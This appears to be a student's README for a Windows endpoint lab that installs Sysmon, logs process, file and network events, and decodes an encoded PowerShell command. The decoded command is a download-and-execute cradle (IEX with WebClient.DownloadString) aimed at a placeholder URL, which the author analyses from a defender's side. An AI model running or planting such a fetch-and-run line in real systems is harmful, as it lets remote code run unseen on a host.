# Sysmon Lab: Windows Endpoint Investigation

## Overview

A hands-on Windows endpoint investigation lab using Microsoft Sysmon. This project explores host-based monitoring, security event collection, and the investigation of encoded PowerShell commands.

The lab was conducted on a Windows host operating system.

## Installation

Sysmon was installed using the SwiftOnSecurity configuration file.

```powershell
.\Sysmon64.exe -i .\sysmonconfig-export.xml
```

The installation was verified using:

```powershell
Get-Service Sysmon64
```

**Status:** Running

## Events Captured

| Event ID | Event Type | Test Performed |
|---|---|---|
| 1 | Process Creation | Opened Notepad and executed PowerShell commands |
| 11 | File Creation | Created a test file in the Temp directory |
| 3 | Network Connection | Generated a PowerShell network connection to Google over port 443 |

Events were investigated through:

`Applications and Services Logs > Microsoft > Windows > Sysmon > Operational`

## Investigation: Encoded PowerShell Command

### Event Details

- **Event ID:** 1 (Process Create)
- **Image:** `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
- **Command:** PowerShell execution using the `-EncodedCommand` parameter.

### Decoded Command

```powershell
IEX (New-Object Net.WebClient).DownloadString('http://example.com')
```

### Analysis

**What did the command do?**

The command attempted to download content from a specified URL using the .NET WebClient object and execute the returned content through `IEX` (Invoke-Expression).

**Why would an attacker use it?**

Attackers may use encoded PowerShell commands to obscure their intentions and make command-line activity harder to interpret. Download-and-execute techniques can also allow scripts to run in memory without first being saved as a conventional script file.

**What did Sysmon capture?**

Sysmon recorded process creation activity, including the executable, command line, timestamp, and process information. The encoded command could then be extracted and decoded for further investigation.

**What did I learn?**

This investigation demonstrated how PowerShell can be used to execute commands that are not immediately understandable from their encoded appearance.

When I executed the command, the downloaded content was not a valid script, resulting in PowerShell failing during execution. Windows Defender had also flagged a similar command earlier in the lab.

This highlighted the importance of combining endpoint monitoring tools with built-in Windows security features.

I also learned about the importance of system hardening, regular patching, and the principle of least privilege in reducing the potential impact of an attacker gaining access to a system.

## Skills Demonstrated

- Sysmon installation and configuration
- Windows Event Viewer investigation
- Process creation analysis
- File creation monitoring
- Network connection investigation
- PowerShell command analysis
- Base64 decoding
- Host-based threat detection
- Basic security incident investigation

## Conclusion

This project provided practical experience in collecting and analysing Windows endpoint telemetry using Sysmon. It demonstrated how process activity, file creation, network connections, and encoded PowerShell commands can be investigated to identify and understand potentially suspicious behaviour.
